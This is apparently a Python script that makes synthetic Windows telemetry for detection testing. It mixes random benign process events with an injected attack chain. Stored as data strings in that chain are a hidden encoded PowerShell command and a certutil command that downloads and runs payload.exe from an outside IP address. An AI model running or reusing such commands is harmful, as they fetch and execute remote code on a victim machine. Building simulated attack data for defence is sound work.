import random
import uuid
from datetime import datetime, timedelta

def generate_telemetry():
    events = []
    base_time = datetime.utcnow() - timedelta(hours=1)
    
    # 1. Generate ~200 benign background events for noise
    benign_processes = [
        "svchost.exe", "chrome.exe", "explorer.exe", "taskhostw.exe", 
        "SearchUI.exe", "Teams.exe", "OneDrive.exe", "lsass.exe",
        "csrss.exe", "wininit.exe"
    ]
    
    for i in range(200):
        timestamp = (base_time + timedelta(seconds=i*5)).isoformat()
        process = random.choice(benign_processes)
        parent = random.choice(benign_processes)
        events.append({
            "timestamp": timestamp,
            "source_ip": f"192.168.1.{random.randint(10, 250)}",
            "destination_ip": f"10.0.0.{random.randint(1, 10)}",
            "user_id": f"USER_{random.randint(100, 999)}",
            "process_name": process,
            "parent_process": parent,
            "command_line": f"C:\\Windows\\System32\\{process} -k netsvcs",
            "hash": uuid.uuid4().hex,
            "auth_status": "SUCCESS"
        })

    # 2. Inject multi-stage attack chain: 
    # explorer.exe -> winword.exe -> powershell.exe -> certutil.exe -> outbound connection to 185.220.101.5:443
    
    attack_time = base_time + timedelta(minutes=10)
    attacker_ip = "185.220.101.5"
    victim_ip = "192.168.1.100"
    user = "USER_666"

    attack_sequence = [
        {
            "timestamp": (attack_time + timedelta(seconds=1)).isoformat(),
            "source_ip": victim_ip,
            "destination_ip": "127.0.0.1",
            "user_id": user,
            "process_name": "explorer.exe",
            "parent_process": "userinit.exe",
            "command_line": "C:\\Windows\\explorer.exe",
            "hash": uuid.uuid4().hex,
            "auth_status": "SUCCESS"
        },
        {
            "timestamp": (attack_time + timedelta(seconds=5)).isoformat(),
            "source_ip": victim_ip,
            "destination_ip": "127.0.0.1",
            "user_id": user,
            "process_name": "winword.exe",
            "parent_process": "explorer.exe",
            "command_line": "\"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE\" /n \"C:\\Users\\USER_666\\Downloads\\invoice.docm\"",
            "hash": uuid.uuid4().hex,
            "auth_status": "SUCCESS"
        },
        {
            "timestamp": (attack_time + timedelta(seconds=10)).isoformat(),
            "source_ip": victim_ip,
            "destination_ip": "127.0.0.1",
            "user_id": user,
            "process_name": "powershell.exe",
            "parent_process": "winword.exe",
            "command_line": "powershell.exe -nop -w hidden -EncodedCommand JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAEkATwAuAE0AZQBtAG8AcgB5AFMAdAByAGUAYQBtACgAWwBDAG8AbgB2AGUAcgB0AF0AOgA6AEYAcgBvAG0AQgBhAHMAZQA2ADQAUwB0AHIAaQBuAGcAKAAiAEgA...",
            "hash": uuid.uuid4().hex,
            "auth_status": "SUCCESS"
        },
        {
            "timestamp": (attack_time + timedelta(seconds=15)).isoformat(),
            "source_ip": victim_ip,
            "destination_ip": "127.0.0.1",
            "user_id": user,
            "process_name": "certutil.exe",
            "parent_process": "powershell.exe",
            "command_line": "certutil.exe -urlcache -split -f http://185.220.101.5:443/payload.exe C:\\Users\\Public\\payload.exe",
            "hash": uuid.uuid4().hex,
            "auth_status": "SUCCESS"
        },
        {
            "timestamp": (attack_time + timedelta(seconds=20)).isoformat(),
            "source_ip": victim_ip,
            "destination_ip": attacker_ip,
            "user_id": user,
            "process_name": "payload.exe",
            "parent_process": "certutil.exe",
            "command_line": "C:\\Users\\Public\\payload.exe",
            "hash": uuid.uuid4().hex,
            "auth_status": "SUCCESS"
        }
    ]

    events.extend(attack_sequence)
    
    # Shuffle slightly, but keeping attack sequence mostly in order by sorting by timestamp
    events.sort(key=lambda x: x["timestamp"])
    
    return events
